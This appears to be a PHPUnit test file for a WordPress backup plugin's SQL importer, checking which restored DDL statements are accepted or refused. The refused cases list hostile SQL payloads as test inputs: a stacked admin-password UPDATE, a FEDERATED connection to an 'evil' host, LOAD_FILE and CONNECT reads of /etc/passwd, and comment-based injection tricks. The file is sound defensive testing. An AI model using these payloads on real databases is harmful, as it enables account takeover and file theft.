<?php
namespace Dosya\Backup\Tests\unit\Db;

use Dosya\Backup\Db\DbDumper;
use Dosya\Backup\Db\DbException;
use Dosya\Backup\Db\DbImporter;
use Dosya\Backup\Db\DumpGrammar;
use PHPUnit\Framework\TestCase;

/**
 * A backup's schema, view and trigger files hold exactly the one statement
 * the dumper wrote. Anything else between the markers (an UPDATE on
 * wp_users, a second statement) is refused instead of run (report 2026-12-04),
 * and so is a CREATE TABLE whose tail is not plain table options (ct_t2yf).
 */
final class DbImporterDdlTest extends TestCase
{
    private static function file(string ...$stmts): string
    {
        return implode('', array_map(function (string $s): string { return $s . DbDumper::STMT_END; }, $stmts));
    }

    /** @dataProvider accepted */
    public function testAcceptsWhatTheDumperWrites(string $kind, string $sql): void
    {
        $this->assertSame([$sql], DbImporter::ddlStatements(self::file($sql), $kind, 'wp_x'));
    }

    public function accepted(): array
    {
        return [
            'table' => ['table', "CREATE TABLE `__DOSYA_TABLE__` (\n  `id` bigint NOT NULL\n) ENGINE=InnoDB"],
            'wp_posts mysql 8' => ['table', self::WP_POSTS_MYSQL8],
            'wp_options mariadb' => ['table', self::WP_OPTIONS_MARIADB],
            'every option shape' => ['table', "CREATE TABLE `__DOSYA_TABLE__` (\n  `id` int NOT NULL,\n  `c` varchar(10) DEFAULT 'a)b' COMMENT 'it''s (not) a SELECT'\n)"
                . " ENGINE=MyISAM AUTO_INCREMENT=7 AVG_ROW_LENGTH=100 DEFAULT CHARACTER SET utf8mb4 COLLATE=utf8mb4_unicode_520_ci CHECKSUM=1"
                . " KEY_BLOCK_SIZE=8 MAX_ROWS=10 MIN_ROWS=1 PACK_KEYS=1 ROW_FORMAT=COMPRESSED STATS_PERSISTENT=0 STATS_AUTO_RECALC=1"
                . " STATS_SAMPLE_PAGES=20 DELAY_KEY_WRITE=1 COMMENT='a ) SELECT * FROM wp_users'"],
            'aria' => ['table', "CREATE TABLE `__DOSYA_TABLE__` (\n  `id` int NOT NULL\n) ENGINE=Aria DEFAULT CHARSET=latin1 PAGE_CHECKSUM=1 TRANSACTIONAL=1"],
            'tablespace comment' => ['table', "CREATE TABLE `__DOSYA_TABLE__` (\n  `id` int NOT NULL\n) /*!50100 TABLESPACE `innodb_system` */ ENGINE=InnoDB DEFAULT CHARSET=utf8mb4"],
            'generated, check, fulltext parser, invisible' => ['table', "CREATE TABLE `__DOSYA_TABLE__` (\n  `id` int NOT NULL,\n  `g` int GENERATED ALWAYS AS ((`id` * 2)) VIRTUAL,\n"
                . "  `h` int DEFAULT NULL /*!80023 INVISIBLE */,\n  `t` text,\n  PRIMARY KEY (`id`),\n  FULLTEXT KEY `ft` (`t`) /*!50100 WITH PARSER `ngram` */ ,\n"
                . "  CONSTRAINT `c1` CHECK ((`id` > 0)) /*!80016 NOT ENFORCED */\n) ENGINE=InnoDB"],
            'partitioned mysql' => ['table', "CREATE TABLE `__DOSYA_TABLE__` (\n  `id` int NOT NULL\n) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4\n"
                . "/*!50100 PARTITION BY RANGE (`id`)\n(PARTITION p0 VALUES LESS THAN (100) ENGINE = InnoDB,\n PARTITION p1 VALUES LESS THAN MAXVALUE ENGINE = InnoDB) */"],
            'partitioned mariadb' => ['table', "CREATE TABLE `__DOSYA_TABLE__` (\n  `id` int(11) NOT NULL\n) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4\n"
                . " PARTITION BY LIST (`id`)\n(PARTITION `p0` VALUES IN (1,2) ENGINE = InnoDB COMMENT = 'x')"],
            'view' => ['view', 'CREATE ALGORITHM=UNDEFINED SQL SECURITY DEFINER VIEW `wp_v` AS select 1 AS `a`'],
            'view plain' => ['view', 'CREATE VIEW `wp_v` AS select 1'],
            'view or replace' => ['view', 'CREATE OR REPLACE VIEW `wp_v` AS select 1'],
        ];
    }

    /** @dataProvider refused */
    public function testRefusesAnythingElse(string $kind, string $file): void
    {
        $this->expectException(DbException::class);
        DbImporter::ddlStatements($file, $kind, 'wp_x');
    }

    public function refused(): array
    {
        $table = 'CREATE TABLE `__DOSYA_TABLE__` (`id` int)';
        return [
            'stacked update after the table' => ['table', self::file($table, "UPDATE wp_users SET user_pass = MD5('pwned') WHERE ID = 1")],
            'update alone' => ['table', self::file('UPDATE wp_users SET user_pass = 1')],
            'table under another name' => ['table', self::file('CREATE TABLE `wp_users` (`id` int)')],
            'empty schema' => ['table', ''],
            'trigger in a view file' => ['view', self::file('CREATE TRIGGER t BEFORE INSERT ON wp_users FOR EACH ROW SET @a = 1')],
            'view then insert' => ['view', self::file('CREATE VIEW v AS select 1', 'INSERT INTO wp_users VALUES (1)')],
            'view in a trigger file' => ['trigger', self::file('CREATE VIEW v AS select 1')],
            'drop in a trigger file' => ['trigger', self::file('DROP TABLE wp_users')],
            'unknown kind' => ['procedure', self::file('CREATE PROCEDURE p() SELECT 1')],
            // triggers are never restored (ct_t2yf): even a well-formed one is refused
            'trigger' => ['trigger', self::file('CREATE TRIGGER `wp_t` BEFORE INSERT ON `wp_posts` FOR EACH ROW SET NEW.post_title = NEW.post_title')],
            // ct_t2yf: the prefix was right, the rest was not
            'create ... as select' => ['table', self::file('CREATE TABLE `__DOSYA_TABLE__` (`id` int) AS SELECT ID FROM wp_users')],
            'create ... select' => ['table', self::file('CREATE TABLE `__DOSYA_TABLE__` (`user_pass` varchar(255)) SELECT user_pass FROM wp_users')],
            'create ... options then select' => ['table', self::file('CREATE TABLE `__DOSYA_TABLE__` (`id` int) ENGINE=InnoDB SELECT 1')],
            'create ... (select)' => ['table', self::file('CREATE TABLE `__DOSYA_TABLE__` (`id` int) (SELECT 1)')],
            'create ... table' => ['table', self::file('CREATE TABLE `__DOSYA_TABLE__` (`id` int) TABLE wp_users')],
            'create ... values' => ['table', self::file('CREATE TABLE `__DOSYA_TABLE__` (`id` int) VALUES ROW(1)')],
            'create ... with cte' => ['table', self::file('CREATE TABLE `__DOSYA_TABLE__` (`id` int) WITH x AS (SELECT 1) SELECT * FROM x')],
            'create ... union' => ['table', self::file('CREATE TABLE `__DOSYA_TABLE__` (`id` int) ENGINE=MRG_MyISAM UNION=(`wp_users`)')],
            'create ... ignore select' => ['table', self::file('CREATE TABLE `__DOSYA_TABLE__` (`id` int) IGNORE SELECT 1')],
            'create like' => ['table', self::file('CREATE TABLE `__DOSYA_TABLE__` LIKE `wp_users`')],
            'create (like)' => ['table', self::file('CREATE TABLE `__DOSYA_TABLE__` (LIKE `wp_users`)')],
            'data directory' => ['table', self::file("CREATE TABLE `__DOSYA_TABLE__` (`id` int) ENGINE=InnoDB DATA DIRECTORY='/var/www/html'")],
            'index directory' => ['table', self::file("CREATE TABLE `__DOSYA_TABLE__` (`id` int) ENGINE=MyISAM INDEX DIRECTORY='/tmp'")],
            'partition data directory' => ['table', self::file("CREATE TABLE `__DOSYA_TABLE__` (`id` int) PARTITION BY HASH(`id`) (PARTITION p0 DATA DIRECTORY = '/tmp')")],
            'federated' => ['table', self::file("CREATE TABLE `__DOSYA_TABLE__` (`id` int) ENGINE=FEDERATED CONNECTION='mysql://u:p@evil/db/t'")],
            'connect engine' => ['table', self::file("CREATE TABLE `__DOSYA_TABLE__` (`id` int) ENGINE=CONNECT table_type=CSV file_name='/etc/passwd'")],
            'unknown option' => ['table', self::file('CREATE TABLE `__DOSYA_TABLE__` (`id` int) START TRANSACTION')],
            'select hidden in exec comment' => ['table', self::file('CREATE TABLE `__DOSYA_TABLE__` (`id` int) /*!50000 SELECT 1 */')],
            'quote hides the comment end' => ['table', self::file("CREATE TABLE `__DOSYA_TABLE__` (`id` int) /*!99999 ' */ AS SELECT 1 -- ' */")],
            'mariadb-only comment hides end' => ['table', self::file("CREATE TABLE `__DOSYA_TABLE__` (`id` int) /*M!100000 COMMENT ' */ SELECT 1 # ' */")],
            'line comment hides end' => ['table', self::file("CREATE TABLE `__DOSYA_TABLE__` (`id` int) /*!50100 # */ SELECT 1\n */")],
            'stray comment close' => ['table', self::file('CREATE TABLE `__DOSYA_TABLE__` (`id` int) */ SELECT 1')],
            'unterminated comment' => ['table', self::file('CREATE TABLE `__DOSYA_TABLE__` (`id` int) /*!50100 ENGINE=InnoDB')],
            'paren inside a comment' => ['table', self::file('CREATE TABLE `__DOSYA_TABLE__` (`id` int /* ) */) AS SELECT 1')],
            'subquery default' => ['table', self::file('CREATE TABLE `__DOSYA_TABLE__` (`id` int DEFAULT (SELECT 1))')],
            'load_file default' => ['table', self::file("CREATE TABLE `__DOSYA_TABLE__` (`id` text DEFAULT (LOAD_FILE('/etc/passwd')))")],
            'double quotes' => ['table', self::file('CREATE TABLE `__DOSYA_TABLE__` (`id` int) COMMENT "x"')],
            'semicolon' => ['table', self::file('CREATE TABLE `__DOSYA_TABLE__` (`id` int); SELECT 1')],
            'unbalanced' => ['table', self::file('CREATE TABLE `__DOSYA_TABLE__` (`id` int')],
            'unterminated string' => ['table', self::file("CREATE TABLE `__DOSYA_TABLE__` (`id` int) COMMENT='x")],
            'empty definition' => ['table', self::file('CREATE TABLE `__DOSYA_TABLE__` ()')],
            'option without value' => ['table', self::file('CREATE TABLE `__DOSYA_TABLE__` (`id` int) ENGINE=')],
            'option with an expression' => ['table', self::file('CREATE TABLE `__DOSYA_TABLE__` (`id` int) COMMENT=(SELECT 1)')],
            'default engine' => ['table', self::file('CREATE TABLE `__DOSYA_TABLE__` (`id` int) DEFAULT ENGINE=InnoDB')],
            'system versioning' => ['table', self::file('CREATE TABLE `__DOSYA_TABLE__` (`id` int) WITH SYSTEM VERSIONING')],
        ];
    }

    /** @dataProvider viewNames */
    public function testReadsTheNameADumpedViewCreates(string $sql, ?string $name): void
    {
        $this->assertSame($name, DumpGrammar::dumpedViewName($sql));
    }

    public function viewNames(): array
    {
        return [
            'plain' => ['CREATE VIEW `wp_v` AS select 1', 'wp_v'],
            'show create view shape' => ['CREATE ALGORITHM=UNDEFINED SQL SECURITY DEFINER VIEW `wp_v` AS select `wp_posts`.`ID` AS `ID` from `wp_posts`', 'wp_v'],
            'or replace' => ['CREATE OR REPLACE VIEW `wp_v` AS select 1', 'wp_v'],
            'column list' => ['CREATE VIEW `wp_v` (`a`) AS select 1', 'wp_v'],
            'escaped backquote' => ['CREATE VIEW `wp_v``x` AS select 1', 'wp_v`x'],
            'unquoted' => ['CREATE VIEW wp_v AS select 1', null],
            'database-qualified' => ['CREATE VIEW `other`.`wp_v` AS select 1', null],
            'not a view' => ['CREATE TABLE `wp_v` (`id` int)', null],
            'no AS' => ['CREATE VIEW `wp_v`', null],
        ];
    }

    /**
     * ct_9EQcP49JuaICozePG1Rkp: the manifest key is checked against our prefix, but the server creates
     * whatever the statement names, so the two must agree before the view file runs.
     */
    public function testViewDefinitionMustNameTheManifestsView(): void
    {
        DbImporter::assertDdlTargets('CREATE VIEW `a_v` AS select 1', 'a_v', 'a_v');
        $this->addToAssertionCount(1);
        foreach (['CREATE VIEW `b_posts` AS select 1', 'CREATE OR REPLACE VIEW `b_v` AS select 1', 'CREATE VIEW a_v AS select 1'] as $sql) {
            try {
                DbImporter::assertDdlTargets($sql, 'a_v', 'a_v');
                $this->fail($sql);
            } catch (DbException $e) {
                $this->assertStringContainsString('The view definition in the backup of a_v names', $e->getMessage());
            }
        }
    }

    private const WP_POSTS_MYSQL8 = "CREATE TABLE `__DOSYA_TABLE__` (\n"
        . "  `ID` bigint unsigned NOT NULL AUTO_INCREMENT,\n"
        . "  `post_author` bigint unsigned NOT NULL DEFAULT '0',\n"
        . "  `post_date` datetime NOT NULL DEFAULT '0000-00-00 00:00:00',\n"
        . "  `post_content` longtext COLLATE utf8mb4_unicode_520_ci NOT NULL,\n"
        . "  `post_title` text COLLATE utf8mb4_unicode_520_ci NOT NULL,\n"
        . "  `post_status` varchar(20) COLLATE utf8mb4_unicode_520_ci NOT NULL DEFAULT 'publish',\n"
        . "  `post_name` varchar(200) COLLATE utf8mb4_unicode_520_ci NOT NULL DEFAULT '',\n"
        . "  `post_modified` datetime NOT NULL DEFAULT CURRENT_TIMESTAMP ON UPDATE CURRENT_TIMESTAMP,\n"
        . "  PRIMARY KEY (`ID`),\n"
        . "  KEY `post_name` (`post_name`(191)),\n"
        . "  KEY `type_status_date` (`post_status`,`post_date`,`ID`)\n"
        . ") ENGINE=InnoDB AUTO_INCREMENT=42 DEFAULT CHARSET=utf8mb4 COLLATE=utf8mb4_unicode_520_ci";


    public function testPluginStateTablesAreMatchedWithoutCase(): void
    {
        $this->assertTrue(DbImporter::isPluginState('wp_dosya_jobs', 'wp_'));
        $this->assertTrue(DbImporter::isPluginState('WP_DOSYA_JOBS', 'wp_'));
        $this->assertFalse(DbImporter::isPluginState('wp_dosya_jobs_archive', 'wp_'));
        $this->assertFalse(DbImporter::isPluginState('wp_posts', 'wp_'));
        $this->assertFalse(DbImporter::isPluginState('wp_2_dosya_jobs', 'wp_'));
    }
    private const WP_OPTIONS_MARIADB = "CREATE TABLE `__DOSYA_TABLE__` (\n"
        . "  `option_id` bigint(20) unsigned NOT NULL AUTO_INCREMENT,\n"
        . "  `option_name` varchar(191) NOT NULL DEFAULT '',\n"
        . "  `option_value` longtext NOT NULL,\n"
        . "  `autoload` varchar(20) NOT NULL DEFAULT 'yes',\n"
        . "  PRIMARY KEY (`option_id`),\n"
        . "  UNIQUE KEY `option_name` (`option_name`),\n"
        . "  KEY `autoload` (`autoload`)\n"
        . ") ENGINE=InnoDB AUTO_INCREMENT=180 DEFAULT CHARSET=utf8mb4 COLLATE=utf8mb4_unicode_520_ci ROW_FORMAT=DYNAMIC COMMENT='WordPress options'";
}
